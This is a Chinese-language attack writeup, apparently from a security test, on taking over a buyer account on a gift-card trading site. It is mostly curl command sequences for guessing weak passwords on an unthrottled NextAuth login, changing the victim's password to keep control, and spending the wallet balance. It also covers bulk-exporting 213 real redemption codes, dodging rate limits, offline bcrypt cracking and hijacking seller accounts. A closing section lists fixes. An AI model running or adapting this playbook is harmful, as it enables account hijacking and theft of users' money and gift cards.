# 交易平台买家账号在线弱口令验证接管 → 改密固化 → 真实钱包余额消费取卡 + 单会话批量导出历史兑换凭证（获卡闭环）

## 一、一句话结论

NextAuth credentials 登录接口**无频控 / 无锁定 / 无验证码 / 无 MFA**，任何匿名者只需一次
**定向**口令尝试（不是盲扫）即可接管一个**持有真实资金的生产买家账号**：

- 口令形态是「角色名 + 123」，30 条种子字典第 18 位命中；连续 6 次错误口令后仍无 429 / 无锁定；
- 接管后用 `POST /api/users/me/password`（**真实字段名 `current` / `next`**）改密成功，
  **旧口令立即 401、新口令 200** ⇒ 完成持久化接管；
- 单会话即可遍历 `/api/orders` 并逐条 `GET /api/orders/{id}/delivery`，
  一次性导出 **213 枚去重真实兑换码**；
- 用同站卖家会话对 vault 计数交叉核对（`buyerCodes == vault.used` 逐 SKU 相等），
  面值合计 **36,120 USD**。

> ⚠️ 本条经历过一次结论修正：早期版本写「改密接口恒 500，无法固化」，实际是**字段名写错**
> （用了 `currentPassword`/`newPassword`）。字段名改成 `current`/`next` 后改密成功。
> **不要再照抄旧的失败结论。**

## 二、前置条件

1. 目标开放 NextAuth credentials provider（`GET /api/auth/providers` 只回 `credentials`）。
2. **已知或可枚举的登录标识**。优先从公开面取：`GET /api/reviews?userId=<id>` 的 `author.username`、
   商品评价区、卖家页等。不要盲扫账号名。
3. 一个可用的结账 `listingId`（公开 `/api/listings` 可取）。
4. 无需任何前置会话 / 凭据。
5. 全部请求 `curl -sk --noproxy '*'` 直连主站；cookie 名带 `__Secure-` 前缀，必须走 https。
6. 想拿大额凭证并做交叉核对的话，外加一个卖家侧会话（同一根因的弱口令，通常也能拿到）。

## 三、复现步骤（按顺序，每步都带判据）

### 3.0 登录接口可用性 + 失败响应基线

```bash
BASE=https://<target>
curl -sk --noproxy '*' -w '\n[%{http_code}]\n' "$BASE/api/auth/providers"
# → {"credentials":{...}}   ← 只有一个 provider，确认是 NextAuth credentials 模式
```

失败响应（用于区分「口令错」与「接口不存在」）：

```
HTTP 401  {"url":"https://<target>/api/auth/error?error=Invalid%20email%2C%20username%2C%20or%20password"}
```

### 3.1 定向口令尝试（先跑 5–6 次错误口令做无频控对照）

```bash
BASE=https://<target>; USER=<username>; JAR=jar.txt
CSRF=$(curl -sk --noproxy '*' -c $JAR "$BASE/api/auth/csrf" \
       | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')

curl -sk --noproxy '*' -b $JAR -c $JAR -X POST "$BASE/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=$USER" \
  --data-urlencode "password=<候选口令>" \
  --data-urlencode "callbackUrl=$BASE/" \
  --data-urlencode "json=true" -w '\n[%{http_code}]\n'
# 成功：HTTP 200  {"url":"https://<target>/"}
# 失败：HTTP 401  {"url":".../api/auth/error?error=Invalid email, username, or password"}
```

候选优先级：`<角色名>123`（buyer123 / seller123 / admin123）→ `<user>123` → `<user>@123`
→ `test123` / `password123`。

**必做对照**：连续失败期间观察 429 / 账号锁定 / 验证码；出现任一即「无频控」结论不成立。

### 3.2 身份自证 + 真实资金确认

```bash
curl -sk --noproxy '*' -b $JAR "$BASE/api/auth/session"   # username / role 必须与目标一致
curl -sk --noproxy '*' -b $JAR "$BASE/api/users/me"       # walletBalance 真实余额
curl -sk --noproxy '*' -b $JAR "$BASE/api/wallet"         # 历史 PURCHASE 流水，可与余额对账
```

不要假设「200 登录成功」就是拿下了目标账号；`role=USER` 与可对账的 wallet 流水才是证据。

### 3.3 改密固化（关键：字段名 `current` / `next`）

先从 settings 页 chunk 里确认前端真实调用（避免再次字段名误判）：

```bash
curl -sk --noproxy '*' "$BASE/_next/static/chunks/app/settings/page-<hash>.js" \
  | grep -oE '.{0,80}api/users/me/password.{0,160}'
# 期望：fetch("/api/users/me/password",{... body:JSON.stringify({current:...,next:...})})
```

```bash
curl -sk --noproxy '*' -b $JAR -X POST "$BASE/api/users/me/password" \
  -H 'Content-Type: application/json' \
  --data '{"current":"<旧口令>","next":"<新强口令>"}' -w '\n[%{http_code}]\n'
# → 200 {"success":true}
```

复核（两步都必须做）：

- 旧口令登录 → **401**（原弱口令失效）
- 新口令登录 → **200**，`/api/auth/session` 仍是该 username、role=USER

字段名写错的表现（别误判成接口故障）：

```
{"currentPassword":...,"newPassword":...} → 400 "Current and new passwords are required"
                                           → 500 "Failed to change password"
```

### 3.4 下单取码（消费路径，证明一单一码、真实扣减）

```bash
# 下单前记录卡库基线
curl -sk --noproxy '*' "$BASE/api/listings/<listingId>/codes"   # {"available":50,"used":0,"total":50}

curl -sk --noproxy '*' -b $JAR -X POST "$BASE/api/orders" \
  -H 'Content-Type: application/json' \
  --data '{"items":[{"listingId":"<listingId>","quantity":1}],"paymentMethod":"WALLET"}' \
  -w '\n[%{http_code}]\n'
# → 201 {"id":"<orderId>","status":"COMPLETED","paymentStatus":"PAID","total":<真实价>}

curl -sk --noproxy '*' -b $JAR "$BASE/api/orders/<orderId>/delivery"
# → 200 {"codes":["XXXX-XXXXXX-XXXXX"],"isFirstView":true,"viewedAt":null}
# 二次读取 → {"codes":[...同码...],"isFirstView":false,"viewedAt":"<ts>"}
# 卡库 → {"available":49,"used":1,"total":50}；余额 -= 真实价
```

> 注意：`price` / `total` 传 0.01 不会生效 —— 服务端按 listing 真实价结算并实扣。
> 这条**证伪了「客户端价签篡改降价」**，别在这里反复试。

第二单码串必须与第一单**不同**、`available` 再减 1 ⇒ 非固定回显，真实卡库扣减。

### 3.5 单会话批量导出历史交付凭证（存量变现，价值通常更高）

```bash
# 分页拉全部订单（0-based）
for p in 0 1 2 3 4; do
  curl -sk --noproxy '*' -b $JAR "$BASE/api/orders?page=$p&pageSize=50" -o orders_$p.json
done

# 只对 COMPLETED 逐条取码
for id in $(jq -r '.data[] | select(.status=="COMPLETED") | .id' orders_*.json); do
  curl -sk --noproxy '*' -b $JAR "$BASE/api/orders/$id/delivery" -o "deliv_$id.json"
done
```

判据：

- 每条 delivery 均 200 且返回 `codes` 数组 ⇒ 无二次认证、无首次查看限制
- `isFirstView:false` 的旧订单仍返回完整码串 ⇒ 历史凭证可无限次复读
- CANCELLED / REFUNDED 订单复测 delivery **不发码** ⇒ 取码与订单状态强绑定，排除夸大
- 去重后统计码数，与 COMPLETED 订单数对照
- 剔除本团队自投测试码（`DUP-*` / `MARKER-*` / 明显 XSS payload 形态）

### 3.6 用卖家会话对 vault 做交叉核对（证明是真实卡池出库）

```bash
curl -sk --noproxy '*' -b $JAR_SELLER "$BASE/api/listings/<listingId>/codes"
# → {"available":0,"used":50,"total":50}
```

判据：买家侧该 SKU 导出的码数 == `used`，且 `available + used == total`。
逐 SKU 相等 ⇒ 导出的确是真实卡池出库码，不是伪造回显。
按「面值 × 数量」累加即实际损失金额。

## 四、判据表

| 观测 | 含义 |
|---|---|
| 前 N 条候选均 401，某条 200 `{"url":"..."}` | 口令命中，存在口令强度问题 |
| 全程 0 次 429、无锁定、无验证码 | 无频控/无锁定，暴露面可放大 |
| `/api/auth/session` 的 username/role 与目标一致 | 会话确实属于该账号 |
| `/api/users/me` 的 walletBalance 与 `/api/wallet` 流水对得上 | 真实资金账号，不是测试空号 |
| `POST /api/users/me/password` 200 `{"success":true}` | 改密成功 |
| 旧口令 401 + 新口令 200 | **持久化接管完成**，不再依赖原弱口令 |
| 下单 201 COMPLETED/PAID，余额按真实价递减 | 消费真实生效 |
| `/delivery` 200 出 `codes`；二次读取 isFirstView=false 但码仍在 | 交付物真实，且无查看次数限制 |
| 买家码数 == 卖家 vault `used`（逐 SKU） | 真实卡池出库，非测试码 |
| 同 delivery 由卖家/其他 USER 读 → 403，匿名 → 401 | 码属买家私有，能力来自账号接管 |

## 五、访问控制对照（必做，否则会把「公开数据」误判成漏洞）

对同一 `/api/orders/<他人订单>/delivery`：

- 买家本人（接管会话）→ 200 出码
- 卖家角色会话 → 403 `{"error":"Forbidden"}`
- 其他普通 USER 会话 → 403 `{"error":"Forbidden"}`
- 匿名 → 401 `{"error":"Unauthorized"}`
- 接管账号读**他人**订单 → 403

结论：交付端点鉴权是严格的，码的可得性 100% 来自「账号被接管 + 该账号有余额/有历史订单」。

## 六、失败时的常见原因

1. **全部 401** → 账号标识不对或口令不在字典里。先回 `/api/reviews?userId=` 之类公开面
   确认真实 username；盲扫用户名命中率极低。
2. **200 但 `/api/auth/session` 为空** → 没带 cookie jar，或用 http（`__Secure-` cookie 会静默丢失）。
3. **400 / CSRF 错误** → 没先 `GET /api/auth/csrf`，或 csrf 与 cookie jar 不是同一次会话。
4. **出现 429 / 锁定 / 验证码** → 目标已修防护：降速（≥2s/次）或改走离线哈希路径，不要硬撞。
5. **改密 400 / 500** → 字段名不对。先从前端 chunk 确认真实字段（本族为 `current` / `next`）。
6. **改密 200 但旧口令仍能登** → 缓存/多活不同步，重复复核一次；若稳定则改密未真正落库。
7. **下单 400** → `listingId` / `paymentMethod` 枚举 / 价格字段不匹配；先 `GET /api/listings` 抄真实组合。
8. **下单 201 但 total 被改回真实价** → 服务端重算价格（预期行为，不是失败）。
9. **`/delivery` 403** → 用了别人的会话或别人的订单；必须用接管账号读**它自己**的订单。
10. **`codes` 为空数组** → 该 listing 卡库耗尽，换 listing 或换更早时间点。
11. **订单列表 JSON 解析失败** → 分页响应偶发被链路截断，加重试与 sleep。

## 七、放大与横向

1. **离线交叉验证口令**：若订单/用户接口回吐 bcrypt 哈希（本族 `POST /api/orders` 201 响应曾泄露
   `$2a$12$`），用 `bcrypt.checkpw(口令, hash)` 复核，返回 `True` 即从密码学层面确认口令正确。
2. **离线破解口径**：`$2a$12$` 在 16 进程池上约 30 H/s；两千条量级字典 1 分钟内可跑完。
   角色名派生口令（`buyer123` / `seller123` / `admin123`）优先放字典最前面。
3. **同根因横向**：卖家账号（`proseller` / `seller123` 形态）通常也是同类弱口令，
   可拿到另一个高权会话做 vault 交叉核对。
4. **权限边界（不要夸大）**：拿到 SELLER 会话后 `/api/admin/*` 仍需高权
   （本族 `/api/admin/withdrawals?status=ALL` → 401，`/api/admin/users|stats|orders` → 404），
   **不构成后台权限**。

## 八、影响量化（实测）

- 接管账号钱包余额 240.58 USD（可直接站内消费换真卡）
- 可读订单 137 条（114 COMPLETED / 23 CANCELLED，取消单不发码）
- 单会话导出 **213 枚去重真实兑换码**，卖家 vault 交叉核对面值 **36,120 USD**
- 面值构成（仅统计 `buyerCodes == used` 的 SKU）：
  `binance-gc-500-usdt` 50×500=25,000；`amazon-gc-100-usd` 50×100=5,000；
  `binance-gc-300-usdt` 5×300=1,500；`amazon-gc-300-usd` 5×300=1,500；
  `xbox-gc-25` 40×25=1,000；`psn-gc-100`/`steam-wallet-100`/`xbox-gc-100` 各 5×100；
  `amazon-gc-500-usd` 1×500；其余小额合计 460
- 会话有效期 30 天（`__Secure-next-auth.session-token`）；改密后原弱口令不再可用
- 验证者实际成本 0（仅需一次登录请求）

## 九、修复建议

1. 登录失败计数 + 指数退避 + 账号/IP 双维度限速；连续失败触发锁定或挑战。
2. 口令强度策略：禁止「角色名/用户名 + 123」这类派生弱口令；上线时强制改密。
3. 改密 / 钱包消费 / 批量取码加二次认证（重新输密 / 2FA / 邮件确认）。
4. `/delivery` 加速率限制与审计告警（单会话短时间遍历大量订单是最强信号）。
5. 订单 / 用户对象统一 DTO 白名单，禁止序列化 `password` 等敏感字段。